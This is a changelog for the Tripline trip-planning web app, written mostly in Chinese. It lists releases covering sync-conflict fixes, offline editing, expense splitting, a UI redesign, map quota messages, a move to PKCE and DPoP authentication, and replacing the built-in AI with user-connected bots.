# Changelog

All notable changes to Tripline will be documented in this file.
Format based on [Keep a Changelog](https://keepachangelog.com/).

## [Unreleased]

### Fixed
- 頁面出錯時改顯示中文錯誤畫面與「重新載入」按鈕，不再出現英文的系統錯誤訊息（#1994）。

## [2.70.0] - 2026-12-29

### Changed
- 行程健檢改版：上方是高優先、中等、低三塊色磚，點一下只看那一級；建議依優先程度分段，寫出第幾天與面向（#1985）。

## [2.69.13] - 2026-12-28

### Fixed
- 支出的同步衝突列出每個人的份數、比例或金額；較早改的欄位沒有採用時會說明是哪一欄（#1960）。
- 離開後被改成只能檢視時，回到行程仍看得到沒存到的備註與時間，備註可以複製（#1961）。

## [2.69.11] - 2026-12-27

### Fixed
- 同一筆同時有刪除衝突和被拒絕的修改時，處理順序不再影響最後留下的內容（#1970）。

## [2.69.9] - 2026-12-27

### Fixed
- 連續幾次同步衝突後，開著的舊表單再存一次，先前輸入的每人分攤不再不見；選了「你的」之後不會被較舊的畫面默默取消（#1958）。
- 離線新增被拒絕後修正重存，另一份舊表單後來改的內容會保留（#1958）。
- 刪除與修改的衝突同時在清單時，刪除前輸入的內容不再蓋掉旅伴的備註或金額（#1958）。
- 裝置時間倒退時，最後輸入的內容不再輸給較早的（#1958）。

## [2.69.7] - 2026-12-27

### Fixed
- 停留點剛發生同步衝突時，線上再改同一欄會先說明，不直接蓋掉旅伴的內容（#1964）。
- 刪除筆記時旅伴剛改過，會先讓你選刪除或保留；離線刪除的列在同步衝突（#1965）。

## [2.69.5] - 2026-12-27

### Fixed
- 離線改筆記時，如果旅伴也改了同一則，兩份內容都會保留，可以選要用哪一份；改的是不同欄位就自動合併（#1957）。
- 筆記已被刪除或沒有存進去時，內容會留在同步衝突裡（#1957）。
- 編輯筆記時旅伴更新了同一欄，會先說明，不直接蓋掉（#1957）。

## [2.69.3] - 2026-12-27

### Fixed
- 連續發生同步衝突時，先後改的欄位都會保留（#1951）。
- 離線改回原本的金額，會確實存進去（#1946）。
- 同一筆支出在同步衝突清單只列一次（#1948）。
- 後來已經存好的內容，不會再被較早的衝突蓋掉；分不出來時會標明哪一份較早（#1950）。
- 同一個帳號在別的分頁重新登入後，舊分頁可以繼續用；換成別的帳號時會說明，不會讓新帳號被登出（#1947）。
- 認不出目前登入的帳號時，離線修改不會用別的帳號送出（#1947）。
- 同步衝突只提醒一次，通知不會讓正在按的按鈕失效（#1945）。
- 分帳還在載入時，也能按「檢視」（#1949）。
- 旅伴只改了分類時，編輯地點資訊仍能存到同一個地點（#1955）。
- 編輯到一半被改成只能檢視時，內容會留在畫面上，離開前先問，備註可以複製（trip-planner.flutter#798）。

## [2.69.1] - 2026-12-26

### Fixed
- 編輯地點資訊時，旅伴改過同一項會先問，不會直接覆蓋；改的是不同項目時兩邊都保留（#1953）。
- 編輯地點資訊時地點或停留點已被移除，會說明原因，輸入的內容還在（#1953）。

## [2.69.0] - 2026-12-26

### Added
- 停留點的時間或備註離開後才發現沒存到時，會說明原因，按「回去處理」就能回到那個停留點，輸入的內容還在（#1937）。
- 旅伴把景點換掉時，你還沒存到的備註會留著，可以存到新景點或放棄；新景點已有備註會先問是否取代（#1937）。

### Changed
- 頁面載入失敗但還有修改沒存到時，會保留導覽列並說明是哪一筆，不會自動重新載入（#1937）。
- 登入失效後在別的分頁換了帳號，原本的頁面會要求重新登入，不會用新帳號送出先前的內容（#1943）。

### Fixed
- 離線時改的內容和旅伴的修改衝突時，沒看過對方的內容一定先問，不會直接覆蓋或刪除（#1943）。
- 支出的金額、幣別與分攤一起處理，選「你的」時整組採用你的版本，不會拼成沒輸入過的組合（#1943）。
- 支出與還款的「修正…」會帶入最後輸入的內容；旅伴改過同一項時，存檔前先問（#1943）。
- 某一趟行程沒有權限時，其他行程的離線修改照常同步（#1943）。

## [2.68.0] - 2026-12-25

### Changed
- 編輯停留點與交通方式改成按右上 ✓ 才儲存，左上 ✕ 可以放棄；沒存就離開會先問（#1909）。
- 停留點、時間或備註沒有存到時，會說明輸入的內容還在（#1939）。

### Removed
- 帳號頁的「通知設定」；Tripline 目前不會傳送通知（#1932）。

### Fixed
- 離線時改的停留點和旅伴的修改衝突時，會自動合併或讓你選，不再遺失；連續改同一處只會問一次（#1909、#1939）。
- 編輯視窗打完字立刻按上一頁，會先問是否捨棄（#1939）。
- 分帳結算拿到新資料後會切到「合併」，換行程也不會沿用上一趟的選擇（#1939）。
- 幣別清單下載失敗後會自動重試（#1939）。
- 視窗和選單打開時，不再搶走剛移動的焦點（#1939）。

## [2.67.0] - 2026-12-25

整個網站的外觀與操作對齊 Apple 內建 App，並與 App 一致（#1908）。

### Added
- **地圖**：太近的停留點會合併成一顆並顯示數量，點一下就放大分開（#1931）。
- **行程**：可以查看異動紀錄，並一次調整整趟行程的順序；行程卡能下載 PDF、匯出 JSON（#1917、#1918）。
- **管理地點**：可以編輯每個地點的分類、訂位與備註（#1930）。
- **健檢**：會列出已歇業與缺少資料的景點，點了直接到那個停留點（#1929）。
- **登入裝置**：可以查看裝置詳情；登出其他裝置前要輸入密碼（#1927、#1928）。
- **收藏**：可以依最近、最早、名稱、地區排序（#1921）。
- **航班筆記**：可以填艙等（#1919）。

### Changed
- 全站換成暖褐色外觀，深色模式改為可可色；按鈕、搜尋欄與選單的大小和樣式一致（#1925、#1914）。
- iPad 版面和電腦一樣，直拿時點左上角按鈕叫出側欄（#1926）。
- 新增與編輯行程、停留點、支出、還款、交通方式與筆記改成視窗，左上取消、右上完成，沒存的內容會先問再捨棄（#1913、#1915、#1919、#1920）。
- 時間軸的停留點改成卡片，點開才看細節，時間和備註可直接修改，也可以拖到另一天的任何位置（#1933、#1923）。
- 搜尋、收藏和自訂的停留點可以一次全部加入（#1916）。
- 新增停留點和換景點的地點搜尋，改成按「搜尋」才查詢（#1935）。
- 地圖鋪滿整個畫面；切換行程可以搜尋；公開行程前會先確認（#1922、#1912）。

### Fixed
- 剛存好又馬上修改時，內容不再被舊資料蓋掉（#1908）。
- 儲存失敗會留在畫面上並可重試；刪除前會寫明對象名稱（#1908）。
- 筆記讀不到時仍可下載 PDF，並說明缺少的內容（#1908）。
- 只有檢視權限的旅伴打開編輯網址，只會看到說明（#1908）。

## [2.66.2] - 2026-12-24

### Changed
- **連結預覽改由 API 提供（#1627）**：分享頁與行程頁的預覽資料改向 API 的公開端點取得，網頁專案不再直接連資料庫。未公開行程的 `/trip/` 連結只顯示通用預覽。

### Fixed
- **Chrome 90 等舊瀏覽器量版面位移時不再丟 `this.o.at is not a function`（Sentry 7851675247）**：Sentry 帶進來的 web-vitals 6 直接呼叫 `Array.prototype.at`（Chrome 92+ 才有）。新增 `src/lib/polyfills.ts`，在 `main.tsx` 第一個載入，並切成獨立 chunk 確保比 Sentry 等第三方 chunk 先執行。

### Maintenance
- **API 契約同步 api 0.6.0（#1786）**：`contracts/openapi.json` 與 `schema.d.ts` 整份同步，移除局部同步例外。
- 相依套件更新（#1751、#1759、#1813、#1815）。

## [2.66.1] - 2026-12-23

### Fixed
- **更新後卡在「載入中」**：網站更新的瞬間開啟頁面，可能存到錯誤的檔案而一直重新載入。現在會自動清掉錯誤的檔案，也不再無限重新載入。

## [2.66.0] - 2026-12-23

### Added
- **交通說明（#1899）**：兩站之間可以有一段說明（例如「10:05 特急」），行程時間軸、列印、PDF 與分享頁都會顯示，匯出檔也會保留。目前由 Bot 填寫，網頁改交通方式時不會清掉。

### Removed
- **每日住宿（#1899）**：地圖、列印、PDF 與分享頁不再另外顯示當天住宿，飯店就是一般停留點。住宿筆記不變；匯入舊檔時，當天還沒有的飯店會成為最後一個停留點。

## [2.65.1] - 2026-12-23

### Changed
- **部署分流（#1825）**：合併 master 只自動更新 stage 網頁，正式站改由維護者手動觸發。stage 的帳號頁最下方會標示「Stage」。

## [2.65.0] - 2026-12-22

### Changed
- **行程排序移進「…」（#1895，與 App 一致）**：行程一覽的排序和「匯入行程 JSON」放在同一個選單，目前的排序打勾；頁面上的排序下拉已移除，手機與桌機相同。
- **帳號鈕改成玻璃圓鈕（#1895）**：手機五個主分頁一致，獨立在最右。桌機入口仍在側邊欄。
- **手機地圖鋪到標題列與景點卡後方（#1895）**：行程下拉與景點卡疊在地圖上，自動縮放會避開它們，Google 標示不被遮住。桌機版面不變。

## [2.64.0] - 2026-12-22

### Added
- **柔褐移到內容層（#1879，依 Apple HIG Branding 2026-09 與 iOS 27 慣例）**：品牌色從控制項移到會捲動的內容層。行程頁最上方是行程 hero（目的地、行程名稱、日期與旅伴，停留點、已記帳、出發倒數三格；行程名稱旁可直接切換行程）；每一天開頭是每日色卡（實心 Day 序號、日期、當天標題、停留點數、距離、時長）；行程一覽有「下一趟」hero，其他行程是目的地色帶卡，已結束的行程另外標示；分帳、收藏、Bot、帳號各有品牌 hero（收藏 0 筆時顯示「0 個地點」）。時間軸節點、連接線與類型小標改柔褐，時間軸上方不再重複停留點數。規則寫在 DESIGN.md「柔褐應出現／不應出現」C1–C8／X1–X7，研究文件一併提交。
- **iOS 27 外框**：手機標題列透明，返回鈕與按鈕組各自在玻璃膠囊上，捲動後有 scroll edge 淡出；行程頁 Day 列滿寬置頂、跟著捲到的那天切換；列表改 inset grouped（圓角 26、列高 ≥60）；每個畫面只有一顆實心柔褐主要動作。

### Changed
- **右上按鈕統一（#1892，與 App 一致）**：行程與分帳是「＋、…」，收藏是「＋、篩選」，各圈成同一顆玻璃膠囊，帳號獨立在最右；「＋」不再是實心柔褐。收藏的地區與類型篩選由篩選鈕開合，手機預設收合、桌機預設展開。
- **主分頁不再顯示大標題（#1892）**：手機的行程、分帳、收藏、Bot 內容往上補滿，讀屏仍讀得到頁面標題。分帳的行程下拉移到標題列左側的玻璃膠囊，捲動後仍可切換。
- **移除目的地會連動國家（#1891）**：由該目的地帶入的國家一併移除；手動加的國家與沒有國家資料的舊目的地不受影響。
- **行程 hero 已記帳**：多幣別時顯示第一個幣別＋「等」，與 App 一致。
- **切換行程**：桌機只留 hero 一個入口，標題列的行程名稱是純文字；手機捲過 hero 後標題列的切換器仍在。
- **返回鈕**：aria-label 一律是「返回〈目的地〉」，由標題列組字。
- **降低透明度／提高對比**：標題列捲動後的 scroll edge 改成不透明、不漸層。
- 收藏未選中篩選維持原本的次要底、次要字；選中改淡柔褐底（ADR-0013）。

### Fixed
- **地圖文字看不清楚（#1892）**：行程下拉、景點卡與 Day 列改用較實的玻璃底，淺色與深色地圖上都讀得清楚。
- **點 Day 後選中變成隔天**：當天內容很短、或跳轉距離較長時，跳轉結束後選中的 Day 會變成下一天。現在點哪一天就選中哪一天，手動捲動後才照常跟著切換。

## [2.63.4] - 2026-12-21

### Changed
- **手機「完成」改打勾圖示、日標籤統一 `Day N`（#1877）**：手機（≤760px）表單頁與操作面板頂列的「完成」改成主色打勾圖示鈕（輔助技術仍讀「完成」、點擊範圍 44×44、停用語意保留）；桌機與「建立／儲存／加入」等文字動作維持文字。行程頁日標籤由 `Day 01` 改為 `Day 1`，並移除日標籤的加寬字距。推翻 #1559 對「完成」顯示文字的決定。

## [2.63.3] - 2026-12-21

### Fixed
- **備選排序／移除遇到版本衝突後一直失敗**：編輯停留點時，若備選清單已在其他分頁或被協作者改過，排序或移除會收到 409 `STALE_ENTRY`；之前收到後不會重抓 `entryPoisVersion`，之後每次排序、移除都必然再失敗，只能整頁重載。現在收到衝突會先重新載入備選清單與版本，提示「已重新載入，請再試一次」；重新載入也失敗時改提示重新整理頁面。不自動重送，避免依舊清單算出的順序蓋掉別人的修改。

## [2.63.2] - 2026-12-21

### Added
- **staging 網頁版自動部署（#1873）**：master 合併後自動建置並部署 `staging.trip-planner-dby.pages.dev`（Beta App 的登入頁），部署後跑 Beta 登入鏈煙霧檢查（authorize 302、授權頁、CORS 預檢）；PR 只建置並檢查產物、不部署。
- **staging 產物檢查**：殘留正式 api 網址、CSP 未換成 staging、帶到正式 Sentry（DSN 或 CSP 回報）都會擋下。

### Changed
- **`scripts/deploy-staging.sh` 收斂成單一來源**：共用常數、產物檢查、煙霧檢查拆成獨立腳本，CI 與手動退路共用。

## [2.63.1] - 2026-12-20

### Changed
- **tp skill 只留 tp-daily-check（#1860、ADR-0018）**：已退場的 AI 聊天與請求相關 tp skill 不再保留，`.claude/skills` 只剩每日健檢。
- **文件移除已刪 skill 的引用**：README、CONTRIBUTING、docs 與 agent 說明不再指向已刪除的 tp skill。

### Added
- **守門測試**：新增測試確認 tp skill 只剩 tp-daily-check，且文件不再引用已刪除的 skill。

## [2.63.0] - 2026-12-20

### Added
- **分帳（#1827）**：旅伴共同墊款、分攤與結算。主 tab 改為五個（行程／地圖／分帳／收藏／Bot，ADR-0017），分帳首頁「我的收支」顯示各幣別應收應付與跟你有關的轉帳；可管理分帳成員、記支出（均分／金額／比例／份數）、記還款、看結算（分開、合併、缺匯率、已結清）。桌機為兩欄版面，新增與編輯用 sheet、明細與分帳成員開在右欄。結算由與 api 逐字相同的分帳核心在前端計算（ADR-0016，CI 以 sha256 比對複本）。
- **行程表單的國家與幣別（#1838、#1848）**：國家改由使用者選、不再預設 JP，抓不到時從常去國家挑；幣別依國家建議，可調整本國、旅行與結算幣別。
- **離線寫入佇列（#1844、#1845）**：沒有網路時，筆記、停留點與分帳的寫入先排進佇列，連線後依序送出；行程與筆記有讀取快取，離線重新整理不會被導去登入頁。
- **衝突待處理（#1846）**：別人同時改過或伺服器拒絕的寫入，逐筆列出讓你選擇保留哪一版或修正。

### Changed
- **離線判斷與提示（#1832）**：換頁造成的請求取消不再算離線；離線提示統一由上方橫幅顯示。
- **主 tab 單一來源（#1831）**：切換行程後，各 tab 停在同一趟。

## [2.62.3] - 2026-12-20

### Changed
- **AASA 加入 Tripline Beta（trip-planner.flutter#687）**：`apple-app-site-association` 新增 `8Z6WVFJ574.com.raychiu.tripline.beta`（`webcredentials` 與 `applinks`），Beta 只登記 `/mobile/beta/oauth/callback`，排在正式 App 之前；正式 App 移除已無人使用的 `/mobile/uat/oauth/callback`（UAT client 改名為 `tripline-mobile-beta`，trip-planner-api#153）。`assetlinks.json` 新增 `com.raychiu.tripline.beta`，列出 Play 主控台「應用程式簽署」頁的三張憑證 SHA-256（先前、使用中的傳統與後量子），正式 App 的指紋不變。Android 不分路徑，Beta 不搶 `/s/` 分享連結要靠 App 端 manifest（trip-planner.flutter#688）。

## [2.62.2] - 2026-12-15

### Fixed
- **外部網址改成另開分頁（#1822）**：停留點說明、備註、備選景點等 markdown 文字裡的 http(s) 連結（含自動轉成連結的裸網址）一律加上 `target="_blank"` 與 `rel="noopener noreferrer"`，點了不會離開 Tripline。站內相對路徑（例如 AI 健檢的 `/trip/:id/health`）、`#` 錨點、`tel:`、`mailto:` 維持同分頁；sanitize 的既有安全規則不變。

## [2.62.1] - 2026-12-15

### Fixed
- **Day 條捲動後邊緣失去玻璃效果**：淡出遮罩原本和玻璃底、模糊、邊框、落影寫在同一個元素上，捲動後邊緣 28px 整段被遮成透明，後面的時間軸直接透出。改成外層 `.tp-map-day-tabs` 負責玻璃，內層 `.tp-map-day-tabs-scroll` 負責捲動與淡出，淡出只作用在 tab 內容；鍵盤聚焦時取消遮罩的行為保留。行程明細與地圖頁的 Day 條都適用，版面不變。
- **點 Day 跳轉後標題被 Day 條蓋住約 7px**：`--day-strip-h` 由 37px 修正為實測的 45px，`--sticky-chrome-h` 補算 Day 條與 titlebar 之間的 8px（新增 `--day-strip-gap`，與 sticky `top` 共用）。
- **scroll-spy 與跳轉對齊取不到 Day 條高度**：`TripPage` 找的是不存在的 `#stickyNav`（實際 id 是 `navPills`），導覽高度一直是 0，對齊程式也找不到 `.day-header`。改用 `getDayStripOffset()` 取得 Day 條高度，對齊套在實際的 day 標題 `.tp-hero`。
- **點不同天跳轉後標題位置不一致**：`TripPage` 在載入與 resize 時以 inline `scrollMarginTop` 寫入 Day 條高度 + 4px，蓋過 CSS 的 `--anchor-scroll-margin`，之後才 render 的 day 標題又拿不到 inline 值。移除 inline 覆寫，跳轉位移只以 `--anchor-scroll-margin` 為準，各天標題都落在 Day 條下方約 9px。

## [2.62.0] - 2026-12-14

### Changed
- **接上新的 Bot 只講操作（#1817）**：第一步直接選「用 Tripline 帳號登入」或「用存取權杖」；刪除「誰會使用這個 Bot？」與群組 bot 提醒，存取範圍預設只勾查看行程、行程範圍預設全部行程（存取權杖改為四步）。畫面不再出現 MCP、OAuth、header、mcp.json 等技術說明，「MCP 網址」改叫「網址」。
- **最後一步照定版重做（#1817）**：置中單一焦點。登入版給網址與「複製網址」；權杖版先給網址再給存取權杖，兩顆同樣的主按鈕，提醒存取權杖要貼進 Bot 的連線設定欄位、不要貼進對話或提示詞。新增「複製給你的 Bot 看」，複製一段給 Bot 讀的連線說明（不含存取權杖）；複製結果以提示顯示。網址與存取權杖換行時不會只剩單一字元。
- **「我的 Bot」類型標籤（#1816）**：「登入授權」改為「帳號登入」，與「存取權杖」對稱。

### Removed
- **mcp.json 範例與「複製範例」（#1817）**：範例會把明文存取權杖整段帶進去，貼進對話就外洩。
- **Bot 分頁的「接入說明」（#1817）**：登入與未登入都不再顯示。

## [2.61.0] - 2026-12-13

### Added
- **地圖查詢額度用完時說明原因與恢復日（#1808）**：搜尋、地址建議、地點詳情、車程重算、交通段編輯與地圖路線遇到 503 `MAPS_QUOTA_EXHAUSTED`／`MAPS_LOCKED` 時，在既有錯誤位置（路線用既有 toast）顯示 api 回的繁中訊息；每月額度用完再接「M 月 D 日恢復」（不寫年，與 app 一致）。文案集中在 `mapsUnavailableMessage`。
- **網頁地圖載入前先登記每月額度（#1810）**：載入 Google Maps JS 前先 `POST /api/maps/load`，非 200 就不載入地圖；每月額度用完顯示「本月地圖額度已用完，M 月 D 日恢復」，手動停用、登記太頻繁、登記失敗各有說明，沿用既有的「地圖暫停服務」區塊。
- **mobile OAuth callback 搬到 web 主站的前置（#1482，尚未實機驗證）**：AASA 的 `applinks.paths` 改為 `/mobile/oauth/callback`、`/mobile/uat/oauth/callback`（加 `/s/*`），並新增 CI 守門（關聯檔結構、`_headers` Content-Type、路徑不與 SPA 衝突、不得新增對舊 `mobile-callback` 主機的引用）。api 過渡期同時接受新舊 callback；ADR-0010 補記。
- **新 api 模式的 e2e（`playwright.newapi.config.js`，CI 有獨立步驟）**：對本機有狀態的假 api（驗 PKCE、DPoP 簽章與 htu／ath／jkt、refresh 輪替與重放撤銷、SSE 一次性 ticket、跨埠 CORS）跑真瀏覽器，涵蓋登入回跳（帳密、Google、state 不符）、重新整理仍登入、401 自動 refresh、重放撤銷、登出後舊憑證失效、SSE ticket、變更密碼與帳號刪除的 fresh-auth。不連外網、不用真實帳號。
- `typedApi`（`src/lib/api/typed.ts`）：契約型別的 typed client，傳輸與錯誤語意沿用 `apiFetch`；變更密碼、刪除帳號、更新顯示名稱三處已改用。

### Changed
- **搜尋地點改帶登入憑證（#1806）**：`/api/poi-search` 改為需登入（trip-planner-api#141），重新載入後先以 refresh token 還原登入再搜尋；搜尋結果不再有評分。
- **點地圖上的 Google 地點改用「只查名稱」（#1809）**：`/api/places/resolve` 帶 `mode=name`，以較便宜的計費方式只取名稱。
- **重算交通時間依 `nextFrom` 續算到完（#1811）**：api 每次最多算一頁，web 帶 `from` 續算並加總結果；同一個 `nextFrom` 重複或超過頁數上限就停止，途中出錯時已算完的頁仍會重新載入。
- 地圖載入失敗時不再依 Google JS 錯誤字串顯示「本月 Google 地圖已達配額，月初恢復」，額度與停用一律走上面的共用文案。
- **移除新 api 登入旗標 `VITE_NEW_API_AUTH`：網站只走新認證（尚未部署，切換日期待定）**：登入（帳密與 Google）、登出與所有 `/api` 請求一律是 PKCE＋DPoP、access token 只放記憶體、refresh 輪替、SSE ticket；`.env.production` 的 `VITE_API_BASE_URL` 指向新 api production。舊的同源 cookie 登入／登出、`/api/oauth/login/google` 連結、cookie 的 SSE（`withCredentials`）與帳號刪除的舊重新驗證導向都已刪除。部署這一版後**所有人需要重新登入一次**；回切要重新部署前一版 web（旗標已不存在，無法用設定回切）。
- `.env.local.example` 補 `VITE_API_BASE_URL`：本機開發現在也必須指定新 api 的網址。

### Fixed
- **三支打網站網域 `/api` 的舊腳本處置（#1675）**：舊入口退役後網站網域 `/api/*` 落到 SPA（200 html），腳本會誤判。`scripts/qa-email-flows.sh` 保留，預設 base 改新 api staging，拒絕網站網域，打 production 需 `TRIPLINE_QA_ALLOW_PRODUCTION=1` 且不可 `--send`；`scripts/smoke/poi-favorites-rename-post-deploy.sh`（PR #474 一次性、直寫 production D1）與 `scripts/seed-demo-account.mjs`（cookie 登入、內嵌預設密碼、寫入資料）刪除。
- **同意鈕改為「同意」；旅伴（共編者）免自己同意，擁有者同意後即可直接用 AI 聊天**：AI 資料同意以擁有者為準——擁有者尚未同意時，旅伴送出會回 `AI_CONSENT_OWNER_REQUIRED` 並提示轉達擁有者；擁有者同意後旅伴不需任何同意。入口閘門與 mint 同步（ADR-0012 修訂）。
- **新 api 模式下邀請頁「切換帳號並繼續邀請」真的會登出**：原本是導覽到 cookie 登出端點，新 api 沒有 cookie，登入其實還在。

### Removed
- **移除 Google 登入（#1643）**：登入頁不再有「使用 Google 登入」按鈕與 `/api/public-config` 探測、`/auth/callback` 回跳頁、auth client 的 `startGoogleLogin`／`finishGoogleLogin` 與其 IndexedDB 暫存；舊入口（`functions/api`）的 `oauth/login/google`、`oauth/callback/google`、`account/delete-reauth` 與相關程式一併刪除。production 48 個帳號全有密碼、0 個 Google 身分。
- **帳號刪除只走密碼確認**：沒有密碼身分的帳號 fail-closed（不提供輸入欄、不送 DELETE，顯示「此帳號沒有設定密碼，無法在此刪除帳號」）；ADR-0009 標為已被取代。`contracts/openapi.json` 與 `schema.d.ts` 同步到 production 現況（117 → 114 條路徑）。

### For contributors
- **第三方服務額度清單（#1807）**：新增 `docs/third-party-quotas.md`；ADR-0005 改寫為手動停用開關＋api 每月總額度。Lighthouse CI 改測 Cloudflare Pages 預覽部署、不再打正式站；移除沒用到的 `nodemailer`、`oidc-provider`。
- `contracts/openapi.json` 整份同步到 api `feat/third-party-quotas`（`/api/maps/load`、`/api/admin/maps-usage`、`MAPS_QUOTA_EXHAUSTED` 錯誤形狀、`/api/places/resolve` 的 `mode`、recompute-travel 的 `from`／`nextFrom`、poi-search 需登入），路徑數 106 → 108。
- 重構：地址查詢解析與錯誤處理抽成 `useAddressLookup`；`usePoiSearch` 的錯誤狀態改為 `{ kind, message }`；重算交通的事件通知與錯誤狀態重設集中到一處。
- 退役舊入口殘留（#1663、#1627 非破壞性部分）：守門測試改為「舊 mobile-callback 主機、網站網域上的 `/api`、已刪除的 mock auth 說明不得出現在現行程式／設定／文件」，移除待清理清單；`oauth-authorize-page` 測試 fixture 改用主站 callback 網址；`.dev.vars.example`、`.env.local.example`、`wrangler.toml` 註解、CLAUDE.md／AGENTS.md／CONTRIBUTING.md 的舊入口與 mock auth 說明同步清掉。歷史 migration、ADR、CHANGELOG 不改寫。
- 測試：新增 `tests/setup-auth-passthrough.ts`（全域把 `src/lib/auth` 換成穿透版，讓只驗畫面的測試維持 `fetch('/api/...')`；測認證本身的檔案以 `vi.unmock` 用真實作）。e2e 與 HIG 的主站建置另建 `dist-e2e`，以 `E2E_AUTH_PASSTHROUGH=1`（vite.config.ts 的 `authPassthrough` 外掛）換成穿透版；真 auth 的流程由 `playwright.newapi.config.js` 對本機假 api 驗證。
- `web-api-contract.test.ts` 的 `KNOWN_GAPS` 清空（`POST /api/oauth/login` 的舊入口分支已刪）。`env-production.test.ts` 改為斷言旗標不再出現在 `.env.production` 與 `src/`。

## [2.60.0] - 2026-12-12

### Added
- **Bot 分頁「我的 Bot」（#1798）**：已登入時 Bot 分頁最上方列出所有接上的 Bot，登入授權與存取權杖同一張清單、以標籤區分，每列顯示權限摘要、行程範圍；存取權杖另顯示最後使用與到期日（剩 7 天內標「即將到期」），登入授權顯示授權時間。點一筆進詳情頁看完整存取範圍與行程，可撤銷（先確認）；存取權杖另有「重新建立」。接入說明移到清單下方、預設收合。
- **「接上新的 Bot」逐步流程 `/bot/connect`（#1799）**：先選連線方式。登入授權給可複製的 MCP 網址與通用步驟；存取權杖依序選誰會使用、存取範圍、行程範圍、名稱與到期日，依「誰會使用」帶入預設值，完成時權杖只顯示一次並附通用設定與「範例」mcp.json。「重新建立」帶入原設定，建好後詢問是否撤銷舊權杖。已填資料中途離開會先確認。

### Changed
- **以連線方式說明 Bot（#1801）**：Bot 相關畫面與文案改以「登入授權」「存取權杖」兩種連線方式說明，Claude、MuseBot 等只當「例如…」舉例；GLOSSARY 新增「連線方式」「登入授權」。
- 帳號設定移除「存取權杖」「已連結的應用程式」兩頁，舊網址導向 `/bot`（`/account/access-tokens/new` 導向 `/bot/connect`）；同意頁改指向「我的 Bot」。

## [2.59.1] - 2026-12-12

### Fixed
- **帳號選單（及所有走 `useSheetBehavior` 的模態 sheet）按 Tab 焦點不再跑出去（#1796）**：焦點陷阱原本只在「焦點在最後／第一個可聚焦元素」時攔 Tab，中間交給瀏覽器原生順序。macOS 的 Safari／WebKit 預設 Tab 只停表單欄位、不停按鈕與連結，所以邊界永遠碰不到，焦點從 sheet 直接跳到背景頁的輸入框或瀏覽器介面。現在原生 Tab 若把焦點帶出 panel，會收回 panel 內（Tab 收到第一個、Shift+Tab 收到最後一個）；巢狀對話框（portal 在外層 panel 之外）裡的 Tab 不受影響。

### For contributors
- `a11y-axe.spec.js`「帳號 sheet 的焦點真的關在裡面」補驗 Shift+Tab，並以 `expect.poll` 等焦點落定。CI 跑 Linux WebKit（Tab 會停所有可聚焦元素，邊界攔截就夠），所以這條在 CI 一直綠、只在 macOS 本機紅；「原生 Tab 跑出 panel 要收回」改由 `tests/unit/dialog-focus-trap.test.tsx` 在 CI 守。

## [2.59.0] - 2026-12-12

### Changed
- **內建 AI 退場，改由你的 Bot 透過公開 MCP 直接讀寫（ADR-0015）**：Tripline 不再自己跑 AI；查看、編輯與健檢行程都交給使用者接上的第三方工具（介面上稱 Bot）。
- **主分頁改為行程、地圖、收藏、Bot，聊天頁退場（#1791）**：新增 Bot 頁（`/bot`），最上方是「讓你的 Bot 管理行程」說明卡；登入後可「建立存取權杖」與「用 Claude 連接」，未登入也看得到完整接入說明。桌機側欄 Bot 放在帳號列上方。`/chat`、`/manage` 舊連結轉到 `/bot`；行程 sheet 拿掉聊天分頁，`?sheet=chat` 舊連結退回地圖。
- **行程健檢與行程筆記改為「請你的 Bot 處理」（#1792）**：健檢頁不再觸發健檢，只顯示最新報告；筆記頁拿掉 AI 生成按鈕。點「請你的 Bot 處理」會顯示含行程名稱的可複製指令與「還沒接 Bot？」連到 Bot 頁；這個面板只對可寫入的成員顯示。Bot 寫入的健檢報告與筆記項目標示「由 {Bot 名稱} 產生於 {日期}」。行程筆記五類空白時都可請 Bot 代寫。⋯ 選單「AI 健檢」改名「行程健檢」。
- **行前須知、緊急聯絡的「AI 產生」標籤改為「Bot 維護」**；「交還 AI 維護」改為「交還 Bot 維護」。
- **檢視成員（viewer）看到沒有健檢報告時只顯示「尚未有健檢報告」**。
- **首頁大標改為「你的行程，你的 Bot」**；首頁、登入頁的「說一句話就改好」「AI 對話記住你」改為接上你的 Bot。
- 通知設定「行程更新通知」說明改為「旅伴改了行程」。

### Removed
- **AI 資料同意與 AI 操作授權退場（#1793）**：帳號設定「AI 與資料」、已連結的應用程式頁與新增行程頁的 AI 授權卡、各處 AI 同意 sheet 一併移除；web 不再呼叫 `/api/account/ai-data-consent`、`/api/account/ai-authorization`。
- **「已排除項目」退場**：行程筆記拿掉「已排除項目」入口、對話框與恢復功能；刪除筆記一律提示「此操作無法復原」，完成後只顯示「已刪除」。

### Fixed
- 分享設定頁的區塊設定（`visibleSections`）同時接受 JSON 字串與陣列，api 改回傳陣列後仍能正確顯示與預選（trip-planner-api#127）。

### For contributors
- `contracts/openapi.json` 與 `src/api/schema.d.ts` 同步 api 整合分支：移除內建 AI 端點（含 `AI_CONSENT_*`、`NOTES_AI_*` 錯誤碼）與筆記排除清單／恢復端點，契約快照路徑數 106；健檢報告與五種筆記列新增來源 Bot 欄位。
- 刪除 ChatPage、useConversation、useRequestSSE、`lib/sse`、AI 同意／授權元件與相關測試；e2e 假 api、HIG 場景與允許清單同步移除已退場端點。
- ARCHITECTURE.md、DESIGN.md、GLOSSARY.md、README 改寫為 Bot 直接寫入。

## [2.57.140] - 2026-12-11

### For contributors
- **修正不穩定測試「owner-missing：剪貼簿寫入失敗時選取文字並提示手動複製」（#1788）**：sheet 開啟後在下一個 animation frame 才把焦點移到「複製這句話」，而 jsdom 的 `focus()` 會清掉 selection；測試若在初始焦點落地前就點擊，剛選取的通知文字會被清掉。測試改為先等焦點落在按鈕上再點擊，並改等 `role="status"` 的文字內容（該元素一開始就存在，`findByRole` 會立刻回傳）。元件行為不變。

## [2.57.139] - 2026-11-14

### Fixed
- **用舊連結 `/trip/:id` 打開行程不再重複抓資料（#1721）**：行程與每日資料原本各抓兩次（轉址前一次、轉址後一次，第一次的結果直接丟掉）。只做轉址的 `/trip/:tripId` 與 `/trip/:tripId/stop/:entryId` 移出 `TripLayout`，轉址前不再抓資料；mock 環境下行程出現時間約從 470ms 降到 200ms。

## [2.57.138] - 2026-11-14

### Fixed
- **切換目前天時，打開的選單與鍵盤焦點不再消失（#1719）**：某天變成目前天時，整天的時間軸原本會被卸載重建（為了重播進場動畫），剛打開的 ⋯ 選單、右鍵選單或聚焦的列會跟著不見。改成同一個節點上重播動畫。
- **剛載入行程時選的天不再被跳回**：網址帶 `#dayN` 或自動定位到今天時，初始定位會延後一個 frame 才切天；使用者若在這之前就點了別天，會被打回去。現在手動選過就不再套用初始定位。

### For contributors
